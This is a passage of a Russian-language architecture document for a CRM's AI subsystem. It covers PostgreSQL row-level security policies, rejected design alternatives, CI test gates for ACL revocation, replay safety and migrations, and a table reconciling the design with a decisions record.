DROP POLICY IF EXISTS ai_rag_bindings_delete ON ai.ai_rag_source_bindings;
CREATE POLICY ai_rag_bindings_delete ON ai.ai_rag_source_bindings FOR DELETE TO ai_gateway_runtime, ai_gateway_worker
    USING (company_id = (SELECT nullif(current_setting('flexcrm.active_company_id', true), '')::uuid));

GRANT SELECT, INSERT, UPDATE, DELETE ON ai.v_ai_run_delegations, ai.ai_rag_source_bindings TO ai_gateway_runtime, ai_gateway_worker;
```

### 3. Отвергнутые альтернативы
1. **Loopback HTTP вызов `AgentRuntime → POST /mcp → McpHub`:** отвергнуто (`08-synthesis` Conflict 3) — заменено прямым in-process вызовом `WireOperationMcpExecutor` в памяти воркера `ai-agent-turns`.
2. **Упрощённый `reserveBudget → settleBudget` без локального PG CAS и без `ReceiptStore::persistWithFsync()`:** отвергнуто (`08-synthesis` Conflict 3) — ломает `S04`/`S05`/`S06` и не защищает от `SIGKILL`/replay.
3. **Развёртывание второго брокера Centrifugo v6 в текущем плане, FPM SSE или `PG LISTEN/NOTIFY`:** отвергнуто (`CF-13`, `ADR-N29`) — единственным production WS-брокером текущего плана закреплён **Laravel Reverb** за портом `RealtimeBroker` (с Redis Streams wakeup для AI-кадров и курсором `ProjectOfficeStream`), а `PG LISTEN/NOTIFY` ломается за PgBouncer `transaction mode`.
4. **Эмбеддинги `vector(1536)` (~8.09 GiB / 1M):** отвергнуто — не проходит по памяти; заменено `halfvec(1024)` + `halfvec_cosine_ops` (и Tier-2 `bit(1024)` при >3M чанков).
5. **Асинхронная репликация ACL в векторном индексе без онлайн батч-проверки:** отвергнуто — допускает окно утечки после отзыва прав на папку или карточку.
6. **Прямая мутация основного тела документа в `vaulter-ai` или отсутствие `WITH (security_invoker = true)` на VIEW:** отвергнуто — обходит рецензирование (`v_document_suggestions`) и RLS владельцем представления.
7. **Оставление ошибочных зависимостей `knowkit*`/`chatom*` в `apps/feed`, `agentools/sdk` в `apps/files` и дубля миграций `ai_catalog_mounts` (`CF-21`):** отвергнуто — вычищается детерминированной генерацией `repositories` (`tools/bin/sync-vendor-repos`) и консолидацией миграции в схеме `ai`.

### 4. Тесты и CI-гейты
- **Контрактные SPI-сьюты (`Gate 7`, PG 19 + PgBouncer `transaction mode`):** `ControLlmLedgerAndClampingSpiTest`, `AgentHubSidecarProtocolSpiTest`, `KnowKitAclRagAndStatelessMcpSpiTest`, `VaulterAiDelegationAndWakeupSpiTest`, `VaulterStorageAndWireSpiTest`.
- **`CI-AI-03` (Zero-Lag ACL):** отзыв доступа к папке Vaulter (за < 2 с до поиска) → онлайн батч Wire ACL и повторная проверка в `knowkit_disclose_evidence` отбрасывают чанк с возвратом `EVIDENCE_NOT_FOUND`.
- **`CI-AI-05` (ControLLM Replay & Crash Safety):** повторный `authorize_dispatch` с `replayed === true` → `DispatchReplayDetectedException` (`0` вызовов `AgentHub`); `kill -9` сразу после `ReceiptStore::persistWithFsync()` → успешная сверка в `ReconcileMeteredDispatchAction`.
- **`CI-AI-09` (64-поточный PgBouncer RLS):** одновременные транзакции под `ai_gateway_runtime`/`ai_gateway_worker` в `pool_mode = transaction` с проверкой `FORCE RLS` и `flexcrm.active_company_id` InitPlan.
- **`CI-AI-11` (Migration Guard & Dual-Migration Fix):** прогон миграций на `template_flexcrm_v1` (включая единую `ai.ai_catalog_mounts` по `CF-21`) проходит чисто; попытка прогона на `flexcrm_control` отклоняется `TenantMigrationGuard`.
- **`CI-AI-12` (S04 Transaction Boundary):** любая попытка открыть сетевой I/O (Wire / `AgentHub`) при `transactionLevel() > 0` → `TransactionBoundaryViolationException`.
- **`CI-AI-13` (OCR Backpressure & HNSW Plan):** лимит `<= 150 стр` / `<= 50 MB` / max 2 OCR jobs per tenant; `EXPLAIN` поискового запроса подтверждает план `halfvec_cosine_ops` с `hnsw.iterative_scan = 'relaxed_order'`.
- **`CI-AI-14` (`OfficeAiBridge` & Purge):** контроль `TTL <= 900s` в `ai.v_ai_run_delegations`, валидация Yjs `strict_profile = true` и запись исключительно в `v_document_suggestions` через `files.documents.apply_proposal`, а также `ai.knowkit.purge_subject`.

---

## Сводная таблица выверки с Конституцией (`plan-new/DECISIONS.md`)

| Точка расхождения в `08-synthesis` | Каноническое решение в `DECISIONS.md` (применено в Кластере 07) | Ссылка |
|---|---|---|
| `Centrifugo v6` как основной WS-брокер | **Laravel Reverb (`:8081`)** + курсор `ProjectOfficeStream` + Redis Streams wakeup для частых AI-кадров + порт `RealtimeBroker` | `CF-13`, `ADR-N29` |
| Точки в именах MCP (`flex.discover_tools`, `office.read`) | Строго `^(?!mcp__)[a-z][a-z0-9_]{2,63}$` (`0` точек: `flex_discover_tools`, `office_read`, автогенерация из `#[ExposeMcp]`) | `CF-09`, `ADR-N03` |
| `packages/core-sdk`, `OperationContributor`, `Modules\Ai\*` | `packages/sdk` (`FlexCrm\Sdk\`), атрибуты на `*Action`/`*Query` в `OperationPipeline` + `ManifestCompiler`, PSR-4 `FlexCrm\Modules\<Module>\` | `CF-01`, `CF-02`, `CF-05` |
| Суффиксы `*Port` в модульных контрактах | Чистые ролевые имена без суффиксов (`PiiGateway`, `WireMcpDispatcher`, `MeteredModelTransport`) | `CF-04`, `ADR-N09` |
| GUC `app.*`, `FOR ALL` / голые `RESTRICTIVE` RLS, роль `ai_schema_owner` | Строго `flexcrm.*`, 4 раздельные политики `RlsPolicyBuilder` с `InitPlan`, роль `ai_gateway_owner` | `CF-06`, `CF-07`, `CF-08` |
| Заголовки `X-Flex-*` | Заголовки `FlexCrm-*` без `X-` (с переходным N−1 окном) и пооперационные Wire URL | `CF-10` |
| Двойная миграция `ai_catalog_mounts` и бан `aifina` | Единая идемпотентная миграция `ai.ai_catalog_mounts`; `aifina` (`app:accounting`) разблокирована под 5D-сужением | `CF-21`, `CF-22` |
